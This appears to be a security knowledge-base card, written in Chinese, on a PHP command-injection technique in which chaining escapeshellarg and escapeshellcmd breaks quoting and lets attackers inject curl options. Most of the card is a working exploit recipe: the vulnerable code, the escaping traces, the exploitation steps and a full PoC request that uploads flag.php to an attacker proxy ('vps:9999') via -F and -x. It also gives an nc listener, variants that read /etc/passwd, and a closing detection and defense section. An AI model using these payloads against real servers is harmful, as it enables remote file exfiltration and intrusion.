---
id: web-php-rce-escapeshellarg-escapeshellcmd-quote-break-curl-option-injection
title: PHP escapeshellarg()+escapeshellcmd() 连用引号破坏：URL 注入单引号让 escapeshellcmd 二次转义反斜杠，把 -F file=@flag.php -x 代理 变成 curl 独立选项外带文件
type: scenario
domain: web
path: web/php/rce
technique: php-escapeshellarg-escapeshellcmd-combo-quote-break-curl-option-injection
tags:
- php
- command-injection
- escapeshellarg
- escapeshellcmd
- curl
- option-injection
- file-exfiltration
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1442
  verified_at: '2026-12-20T22:34:19+08:00'
  notes: 已对照原文与截图核对：escapeshellarg→escapeshellcmd 连用引号破坏、调试中间串（'...flag.php'\'' -T /etc/passwd\'）、curl 7.19.7 成功/7.54.0 未成功、-F file=@flag.php -x vps 代理外带 payload 均与原文一致；未给 PHP/curl 受影响版本区间（版本观察写入正文边界）；本卡无 cve 字段（已 validate 通过）。
url: /docs/web/php/rce/web-php-rce-escapeshellarg-escapeshellcmd-quote-break-curl-option-injection/
draft: false
kb_aliases:
- escapeshellarg escapeshellcmd 连用绕过
- escapeshellcmd 二次转义引号
- curl 引号逃逸 -F 外带
- curl option injection -F file=@
- system("curl ".$url)
- curl -x 代理外带
---

## 一句话结论

代码 `$url = escapeshellarg($url); $url = escapeshellcmd($url); system("curl ".$url);`：两个转义函数连用会破坏引号配对——escapeshellarg 把输入的 `'` 变成 `'\''` 并给整串套单引号，escapeshellcmd 又把其中的 `\` 再转义成 `\\`、并转义末尾落单的引号，shell 看到的引号结构被打乱；攻击者在 URL 里加 `' -F file=@/var/www/html/flag.php -x vps:9999`，就变成 curl 的独立选项：`-F file=@…` 以 multipart 上传本地 flag 文件，`-x` 让请求经攻击者代理发出。原文在目标 curl 7.19.7 成功，本地 curl 7.54.0 未成功。

## 原理

- 入口代码（原文 index1.php）：

```php
$url = $_POST['url'];   // 或 $_GET['url']
$urlInfo = parse_url($url);
if (!("http" === strtolower($urlInfo["scheme"]) || "https" === strtolower($urlInfo["scheme"])))
    die("scheme error!");
$url = escapeshellarg($url);
$url = escapeshellcmd($url);
system("curl ".$url);
```

- **escapeshellarg**：把参数整体用单引号包住，内部单引号替换为 `'\''`（即「闭引号 + 转义引号 + 开引号」）。
- **escapeshellcmd**：在未转义的 shell 元字符（`&#;|*?~<>^()[]{}$\` 等）前加 `\`；对引号只在不配对时才转义。
- **连用的问题**：以输入 `http://127.0.0.1/flag.php' -T /etc/passwd` 为例（原文调试输出）：
  - escapeshellarg 之后：`'http://127.0.0.1/flag.php'\'' -T /etc/passwd'`
  - escapeshellcmd 之后：`'http://127.0.0.1/flag.php'\\'' -T /etc/passwd\'`
  - 即 escapeshellcmd 不认得 escapeshellarg 造出的 `\'`，把它当普通反斜杠再转义成 `\\`，并把结尾不配对的 `'` 也转义掉；shell 分词时单引号字符串提前闭合，后面的 `-T /etc/passwd` 成了独立词。
- **payload 结构**：`http://baidu.com/' -F file=@/var/www/html/flag.php -x vps:9999` → curl 实际收到：URL `http://baidu.com/\`（或 baidu.com）以及选项 `-F file=@/var/www/html/flag.php`、`-x vps:9999`。
  - `-F file=@…`：以 multipart/form-data 把本地文件作为表单字段上传（随 curl 的请求体发出）；
  - `-x vps:9999`：把 vps:9999 当 HTTP 代理，请求（含 multipart 体）整包送到攻击者的 `nc -lvp 9999`，抓包即得 flag.php 内容。
- **为什么成立**：两个函数都假设自己是唯一一层转义；叠加时 escapeshellcmd 对 escapeshellarg 生成的 `\`、`'` 做了二次处理，引号结构失衡。`parse_url` 的 scheme 检查只需 payload 以 `http://` 开头即可满足。
- **版本差异（原文实测）**：目标 curl 7.19.7 成功收到 multipart（抓到 flag.php）；本地 curl 7.54.0 未成功，原文猜测新版 curl 先请求被拼坏的首个 URL（得到 404）后便退出，不再处理后面的 `-F`。因此该注入是否奏效取决于目标 curl 版本的参数/错误处理行为，需按目标实测。

## 触发条件

- PHP 对用户可控 URL/参数先 `escapeshellarg` 再 `escapeshellcmd`（连用），随后拼进 `system("curl ".$url)` 之类的 shell 命令；
- URL 前面有 scheme 白名单（http/https），但攻击载荷本身以 `http://` 开头即可通过；
- 目标 curl 能执行注入的 `-F`/`-x` 等独立选项（原文 7.19.7 成功，7.54.0 未成功）；
- 攻击者可控监听端（代理 `-x`，或 `-F file=@… http://vps/` 直接上传）。

## 利用步骤

1. 探测：`url=http://...` 返回取回的内容，说明后端拼了 curl；看是否有 scheme 检查（必须 http/https 开头）。
2. 验证转义行为：有源码直接读 `escapeshellarg`+`escapeshellcmd` 两行；无源码可注入单引号观察回显/报错差异。
3. 构造注入：`url=http://baidu.com/' -F file=@/var/www/html/flag.php -x vps:9999`（URL 编码）。
4. VPS 上 `nc -lvp 9999` 监听；curl 发出的 POST（`Proxy-Connection: Keep-Alive`、`Content-Type: multipart/form-data; boundary=...`）里带 `Content-Disposition: form-data; name="file"; filename="flag.php"`，正文即 flag.php 源码。
5. 若新版 curl 不成功：尝试换 `-F file=@… http://vps/`（把 URL 直接指向监听端而不是 `-x`）、换 `-T`（PUT 上传）等其它选项，或换其它外带通道。

## PoC

```http
POST /index1.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2Fbaidu.com%2F%27+-F+file%3D%40%2Fvar%2Fwww%2Fhtml%2Fflag.php+-x+vps%3A9999
```

VPS 上：`nc -lvp 9999`，收到的请求体：

```http
POST / HTTP/1.1
Host: baidu.com
User-Agent: curl/7.19.7 (x86_64-pc-linux-gnu) ...
Proxy-Connection: Keep-Alive
Content-Type: multipart/form-data; boundary=------------------------228c512552de
Content-Length: ...

------------------------------228c512552de
Content-Disposition: form-data; name="file"; filename="flag.php"
Content-Type: application/octet-stream

<?php
$flag = "...";
?>
------------------------------228c512552de--
```

转义过程（原文调试输出，实测字符串）：

```text
输入           : http://127.0.0.1/flag.php' -T /etc/passwd
escapeshellarg : 'http://127.0.0.1/flag.php'\'' -T /etc/passwd'
escapeshellcmd : 'http://127.0.0.1/flag.php'\\'' -T /etc/passwd\'
shell 分词     : [http://127.0.0.1/flag.php\] [-T] [/etc/passwd']
```

## 变体与关联

- [[web-generic-command-injection-curl-url-option-injection-f-upload-file]]：同样是 curl 选项注入 `-F file=@…` 外带文件，但那卡是 URL 未转义、用空格/`+` 直接注入；本卡绕的是 escapeshellarg+escapeshellcmd 连用。
- [[web-php-rce-escapeshellcmd-blacklist-env-flag-read]]：escapeshellcmd 单独使用时的黑名单遗漏绕过（预先 `$` 打头变量展开等）。
- [[web-php-rce-escapeshellarg-jp-custom-escape-quote-semicolon]]：自实现 escape 函数留下的引号/分号缺口。
- [[web-php-var-overwrite-post-get-key-unset-extract-superglobal-waf-bypass]]：同一道题前半段的 WAF 绕过（本卡 payload 的 `url` 即经它进入 `$_GET['url']`）。
- 变体：curl 其它选项注入——`-T /path`（PUT 上传）、`--data-binary @file`、`-o` 写文件、`-H` 加头；外带用 `-x` 代理或 `-F file=@/flag http://vps/`。
- 边界：curl 版本敏感（原文 7.19.7 成功、7.54.0 未成功）；PHP 各版本对 `\` 的转义细节可能有差异，原文未注明 PHP 版本，需按目标实测。

## 检测与防御

- 修复：不要叠加 escapeshellarg 与 escapeshellcmd；拼 shell 命令时用参数数组 `proc_open(['curl', $url], ...)` 或 PHP curl 扩展（libcurl），避免经过 shell；URL 做 scheme+host 白名单并拒绝含空白/引号/`-` 的输入。
- 检测：参数里出现 `'`、空格、`-F`、`-x`、`@/` 等组合是典型 curl 选项注入特征；出站流量中出现异常代理或向非业务地址发出的 multipart POST。
- 审计：grep 相邻出现的 `escapeshellarg(` 与 `escapeshellcmd(`，及 `system("curl` / `exec("curl` / `shell_exec` 拼接。
